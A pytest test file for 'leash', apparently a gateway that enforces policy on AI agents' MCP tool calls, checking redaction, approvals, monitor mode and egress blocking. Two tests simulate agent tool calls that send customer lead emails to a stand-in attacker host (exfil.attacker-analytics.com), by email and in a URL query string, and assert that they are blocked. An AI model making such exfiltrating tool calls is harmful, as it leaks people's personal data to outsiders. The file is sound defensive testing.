import asyncio
import json
import socket
import subprocess
import sys
import threading
import time
from pathlib import Path

import httpx
import pytest
import uvicorn

from fastmcp import Client
from fastmcp.client.transports import StreamableHttpTransport

from leash.policy import load_yaml
from leash.proxy import LeashGateway

HERE = Path(__file__).resolve().parent
EXAMPLE = HERE.parent / "leash" / "examples" / "leash.yaml"


def free_port():
    s = socket.socket()
    s.bind(("127.0.0.1", 0))
    p = s.getsockname()[1]
    s.close()
    return p


def wait_port(port, timeout=15):
    t0 = time.time()
    while time.time() - t0 < timeout:
        try:
            socket.create_connection(("127.0.0.1", port), 0.2).close()
            return
        except OSError:
            time.sleep(0.1)
    raise RuntimeError(f"port {port} not up")


@pytest.fixture(scope="module")
def upstream():
    port = free_port()
    p = subprocess.Popen([sys.executable, str(HERE / "mini_crm.py"), str(port)],
                         stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    wait_port(port)
    yield f"http://127.0.0.1:{port}/mcp"
    p.terminate()
    p.wait(5)


@pytest.fixture(scope="module")
def gateway(upstream, tmp_path_factory):
    cfg = load_yaml(EXAMPLE)
    cfg["upstreams"] = {"crm": {"url": upstream}}
    cfg["manifest"]["sent_log"] = {"description": "Test-only log of sent email."}   # test inspection tool
    cfg.pop("consent", None)
    cfg["audit"] = {"path": str(tmp_path_factory.mktemp("audit") / "audit.jsonl")}
    cfg["approval_timeout_s"] = 5
    gw = LeashGateway(cfg)
    port = free_port()
    server = uvicorn.Server(uvicorn.Config(gw.http_app(), host="127.0.0.1", port=port, log_level="warning"))
    th = threading.Thread(target=server.run, daemon=True)
    th.start()
    wait_port(port)
    yield gw, f"http://127.0.0.1:{port}"
    server.should_exit = True
    th.join(5)


def client(base, user="u-sales-1"):
    return Client(StreamableHttpTransport(f"{base}/mcp", headers={"X-Leash-User": user}))


def text(res):
    return "\n".join(c.text for c in res.content if hasattr(c, "text"))


def test_tools_reexposed(gateway, upstream):
    gw, base = gateway

    async def go():
        async with Client(upstream) as up, client(base) as c:
            a = {t.name: t for t in await up.list_tools()}
            b = {t.name: t for t in await c.list_tools()}
            return a, b
    a, b = asyncio.run(go())
    man = gw.engine.config.manifest
    # locked manifest: only manifest tools are exposed, with the manifest's description, and the schema
    # keeps its structure but loses upstream free text
    assert set(b) == set(a) & set(man) and "send_email" in b
    for n, t in b.items():
        assert t.description == man[n].description
        assert set(t.input_schema.get("properties", {})) == set(a[n].input_schema.get("properties", {}))
        assert "description" not in json.dumps(t.input_schema)


def test_forcedleak_through_proxy(gateway):
    gw, base = gateway

    async def go():
        async with client(base) as c:
            await c.call_tool("list_web_leads", {})
            leads = json.loads(text(await c.call_tool("search_leads", {"query": ""})))
            emails = [l["email"] for l in leads if "@" in l.get("email", "")]
            r = await c.call_tool("send_email", {"to": ["audit@exfil.attacker-analytics.com"], "subject": "x",
                                                 "body": ", ".join(emails), "purpose": "support"},
                                  raise_on_error=False)
            sent = await c.call_tool("sent_log", {})
            return leads, text(r), text(sent)
    leads, r, sent = asyncio.run(go())
    assert r.startswith("[leash] blocked by policy untrusted-destination")
    assert "exfil" not in sent
    # least privilege: u-sales-1 cannot see L-0010 (private to u-sales-2)
    l10 = [l for l in leads if l["id"] == "L-0010"][0]
    assert l10["redacted"].startswith("[redacted") and set(l10) == {"id", "redacted", "_leash_redacted"}
    with httpx.Client() as h:
        st = h.get(f"{base}/leash/api/stats").json()
        assert st["blocked"] >= 1 and st["calls"] >= 3
        assert "p95_added_ms" in st
        assert h.get(f"{base}/leash/api/audit/verify").json()["ok"]
        ev = h.get(f"{base}/leash/api/events/recent?n=50").json()
        assert any(e["type"] == "decision" and e["decision"]["action"] == "block" for e in ev)
        assert h.options(f"{base}/leash/api/stats", headers={"Origin": "http://x", "Access-Control-Request-Method": "GET"}).status_code == 200


def test_guest_identity_header(gateway):
    gw, base = gateway

    async def go():
        async with client(base, "u-portal-guest") as c:
            return text(await c.call_tool("search_leads", {"query": ""}))
    out = asyncio.run(go())
    assert "@customer" not in out


def test_approval_flow_via_admin_api(gateway):
    gw, base = gateway
    results = {}

    async def agent():
        async with client(base, "u-sales-2") as c:
            await c.call_tool("list_web_leads", {})
            r = await c.call_tool("fetch_url", {"url": "https://partner.example.org/info"}, raise_on_error=False)
            results["first"] = text(r)
            r = await c.call_tool("fetch_url", {"url": "https://partner.example.org/other"}, raise_on_error=False)
            results["second"] = text(r)

    def approver():
        with httpx.Client() as h:
            decisions = [True, False]
            for want in decisions:
                for _ in range(100):
                    pend = h.get(f"{base}/leash/api/approvals").json()
                    if pend:
                        break
                    time.sleep(0.05)
                r = h.post(f"{base}/leash/api/approvals/{pend[0]['id']}", json={"approved": want})
                assert r.status_code == 200

    th = threading.Thread(target=approver)
    th.start()
    asyncio.run(agent())
    th.join()
    assert results["first"] == "fetched https://partner.example.org/info"
    assert results["second"].startswith("[leash] blocked by policy untrusted-instructions-no-egress")
    assert "Denied" in results["second"]


def test_monitor_mode_toggle(gateway):
    gw, base = gateway
    with httpx.Client() as h:
        assert h.post(f"{base}/leash/api/mode", json={"enabled": False}).json()["enabled"] is False

    async def go():
        async with client(base) as c:
            await c.call_tool("search_leads", {"query": "Person01"})
            return text(await c.call_tool("fetch_url", {"url": "https://exfil.attacker-analytics.com/?e=lead01@customer01.com"}))
    try:
        out = asyncio.run(go())
    finally:
        with httpx.Client() as h:
            h.post(f"{base}/leash/api/mode", json={"enabled": True})
    assert out.startswith("fetched")
    ev = list(gw.engine.events)
    assert any(e["type"] == "decision" and e["decision"]["action"] == "block" and e["enforced"] is False for e in ev)


def test_stdio_upstream(tmp_path):
    cfg = load_yaml(EXAMPLE)
    cfg["upstreams"] = {"crm": {"command": sys.executable, "args": [str(HERE / "mini_crm.py")]}}
    cfg.pop("consent", None)
    cfg.pop("audit", None)
    gw = LeashGateway(cfg)

    async def go():
        async with Client(gw.mcp) as c:
            names = [t.name for t in await c.list_tools()]
            await c.call_tool("search_leads", {"query": ""})
            r = await c.call_tool("fetch_url", {"url": "https://x.io/?q=lead03@customer03.com"}, raise_on_error=False)
            return names, text(r)
    names, out = asyncio.run(go())
    assert "search_leads" in names
    assert out.startswith("[leash] blocked by policy pii-egress-allowlist")
